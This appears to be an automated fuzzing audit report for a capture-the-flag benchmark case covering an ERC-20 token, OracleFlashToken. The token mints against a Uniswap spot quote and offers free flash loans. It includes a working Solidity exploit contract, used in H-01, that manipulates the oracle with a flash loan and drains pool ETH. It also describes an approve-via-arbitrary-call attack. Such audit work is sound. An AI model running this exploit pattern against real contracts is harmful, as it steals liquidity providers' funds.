# Ultrafuzz report

| Issue id | Title |
| --- | --- |
| H-01 | [[H-01] - `mint` prices tokens from a manipulable spot quote, and the free flash loan funds the manipulation](#h-01---mint-prices-tokens-from-a-manipulable-spot-quote-and-the-free-flash-loan-funds-the-manipulation) |
| M-01 | [[M-01] - ETH paid to `mint` is locked in the token contract](#m-01---eth-paid-to-mint-is-locked-in-the-token-contract) |
| L-01 | [[L-01] - `flashLoan` makes arbitrary calls from the token contract, letting a caller approve itself on tokens the contract holds](#l-01---flashloan-makes-arbitrary-calls-from-the-token-contract-letting-a-caller-approve-itself-on-tokens-the-contract-holds) |

The report contains 3 issues, with severity distribution 1 high, 1 medium, and 1 low.

Ultrafuzz is an automated smart-contract fuzzing campaign assistant. Issues below are machine-generated findings that must be manually validated. This report is not a security review and does not guarantee the protocol is secure.

## Run summary

- Run ID: `ctfbench-case-07-ultrafuzz`
- Repository: `unavailable`
- Commit: `unavailable`
- Elapsed time: `~0m 41s (share of a 7m 38s single-session run over 11 cases)`
- Models used: `Claude (Kiro workflow default model; the exact model version string is not exposed inside the session)`
- Tokens used: `unavailable`
- Estimated spend: `unavailable`
- Audit profile: `default (reduced, manually executed; see run.md)`

Target: `src/Contract.sol`, `OracleFlashToken`, an ERC-20 minted against a Uniswap V1 spot quote with free flash minting.

## [H-01] - `mint` prices tokens from a manipulable spot quote, and the free flash loan funds the manipulation

Attacker can flash-mint a large amount of OFT, sell it into the OFT/ETH Uniswap pool to crash the spot price, and call `mint` while `getEthToTokenInputPrice` returns an inflated token amount, which leads to OFT being minted far below fair value. The attacker then buys back the borrowed amount, repays the flash loan and keeps the difference in ETH, paid by pool liquidity providers. In the harness, 1 ETH turned into 51.78 ETH taken from a 100 ETH / 100k OFT pool in one transaction.

### Severity

- **Impact**: High: Liquidity providers lose about half the pool's ETH in the harness; holders are diluted by underpriced minting.
- **Likelihood**: High: Any account can run the attack atomically; `flashLoan` is permissionless and fee-free.
- **Source nodes**: `dynamic:class:scsvs-oracle-manipulation`, `external-dependency-boundaries`, `goal-roaming`

### Proof of Concept

1. Pool holds 100 ETH and 100k OFT; Attacker holds 1 ETH.
2. Attacker `flashLoan`s 1,000,000 OFT to itself and sells it to the pool.
3. Attacker calls `mint{value: 1 ether}` at the crashed price.
4. Attacker buys back the shortfall, repays the loan and ends with 51.78 ETH.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "target/Contract.sol";

// Uniswap V1 style constant-product OFT/ETH exchange
contract MockExchange is Uniswap {
    OracleFlashToken public oft;

    function setToken(OracleFlashToken t) external { oft = t; }

    function _in(uint256 i, uint256 rin, uint256 rout) internal pure returns (uint256) {
        return (i * 997 * rout) / (rin * 1000 + i * 997);
    }

    function _out(uint256 o, uint256 rin, uint256 rout) internal pure returns (uint256) {
        return (rin * o * 1000) / ((rout - o) * 997) + 1;
    }

    function getEthToTokenInputPrice(uint256 ethSold) external view returns (uint256) {
        return _in(ethSold, address(this).balance, oft.balanceOf(address(this)));
    }

    function ethCostForTokens(uint256 tokens) external view returns (uint256) {
        return _out(tokens, address(this).balance, oft.balanceOf(address(this)));
    }

    // sell OFT for ETH
    function tokenToEthSwap(uint256 tokensSold) external returns (uint256 ethOut) {
        ethOut = _in(tokensSold, oft.balanceOf(address(this)), address(this).balance);
        oft.transferFrom(msg.sender, address(this), tokensSold);
        payable(msg.sender).transfer(ethOut);
    }

    // buy an exact amount of OFT with ETH
    function ethToTokenSwapOutput(uint256 tokensBought) external payable {
        uint256 cost = _out(tokensBought, address(this).balance - msg.value, oft.balanceOf(address(this)));
        require(msg.value >= cost, "cost");
        oft.transfer(msg.sender, tokensBought);
        if (msg.value > cost) payable(msg.sender).transfer(msg.value - cost);
    }

    receive() external payable {}
}

contract Attacker {
    OracleFlashToken oft;
    MockExchange ex;

    constructor(OracleFlashToken o, MockExchange e) { oft = o; ex = e; }

    function attack(uint256 loan) external {
        oft.flashLoan(loan, address(this), abi.encodeCall(this.onLoan, (loan)));
    }

    function onLoan(uint256 loan) external {
        oft.approve(address(ex), type(uint256).max);
        ex.tokenToEthSwap(loan);                 // dump borrowed OFT: spot price of OFT collapses
        oft.mint{value: 1 ether}();              // mint at the manipulated spot quote
        uint256 have = oft.balanceOf(address(this));
        if (have < loan) {
            uint256 need = loan - have;
            ex.ethToTokenSwapOutput{value: ex.ethCostForTokens(need)}(need);
        }
        oft.transfer(address(oft), loan);        // repay
    }

    receive() external payable {}
}

contract OracleFlashTest is Test {
    MockExchange ex;
    OracleFlashToken oft;

    function setUp() public {
        ex = new MockExchange();
        oft = new OracleFlashToken(address(ex));
        ex.setToken(oft);
        // seed: a liquidity provider mints OFT at the fair price and adds 100 ETH / 100k OFT
        vm.deal(address(this), 1000 ether);
        // bootstrap reserves directly (exchange needs OFT before any quote exists)
        deal(address(oft), address(ex), 100_000e18, true);
        vm.deal(address(ex), 100 ether);
    }

    function test_honestQuote() public view {
        uint256 q = ex.getEthToTokenInputPrice(1 ether);
        assertApproxEqRel(q, 987e18, 0.01e18);
    }

    function test_flashLoanManipulatesMintOracle() public {
        Attacker a = new Attacker(oft, ex);
        vm.deal(address(a), 1 ether);
        uint256 poolEthBefore = address(ex).balance;
        a.attack(1_000_000e18);
        emit log_named_uint("attacker ETH after (wei)", address(a).balance);
        emit log_named_uint("pool ETH lost (wei)", poolEthBefore - address(ex).balance);
        assertGt(address(a).balance, 40 ether, "attacker turned 1 ETH into >40 ETH");
        // the 1 ETH paid to mint is stranded: the token has no ETH withdrawal path
        assertEq(address(oft).balance, 1 ether);
    }
}
```

### Remediation

Price `mint` with a manipulation-resistant source such as a TWAP or Chainlink feed instead of `getEthToTokenInputPrice`, and block `mint` while a `flashLoan` is in progress.

## [M-01] - ETH paid to `mint` is locked in the token contract

User pays ETH to `mint` which leads to the ETH staying in `OracleFlashToken` forever, because the contract has no function that sends ETH out.

### Severity

- **Impact**: Medium: All mint proceeds are permanently unusable by the project.
- **Likelihood**: High: Every mint adds to the locked balance.
- **Source nodes**: `payable-fallback-accounting`

### Proof of Concept

1. User calls `mint{value: 1 ether}`.
2. The token contract's ETH balance is 1 ETH and no function can move it.

### Remediation

Add an access-controlled withdrawal of mint proceeds or forward `msg.value` to a treasury inside `mint`.

## [L-01] - `flashLoan` makes arbitrary calls from the token contract, letting a caller approve itself on tokens the contract holds

Attacker can call `flashLoan(amount, address(token), approve(attacker, max))`, which leads to the token contract approving the attacker. The repayment check passes because the flash-minted tokens are minted to the token itself. The attacker can then `transferFrom` any OFT that users mistakenly sent to the token contract.

### Severity

- **Impact**: Low: Only tokens accidentally sent to the contract are at risk.
- **Likelihood**: High: One public call.
- **Source nodes**: `external-dependency-boundaries`

### Proof of Concept

1. User mistakenly sends OFT to the token contract.
2. Attacker calls `flashLoan` with `target` set to the token and `approve` calldata.
3. Attacker calls `transferFrom` to take the stuck tokens.

### Remediation

Reject `target == address(this)` in `flashLoan` and call a fixed borrower callback interface instead of arbitrary `data`.

## Property implementation coverage

`unavailable` (stateful invariant pipeline not run in this reduced mode).

## Goal search coverage

Threat goals and class goals were derived per case from the threat model; see the source nodes on each issue.

## Non-production outcomes

None.
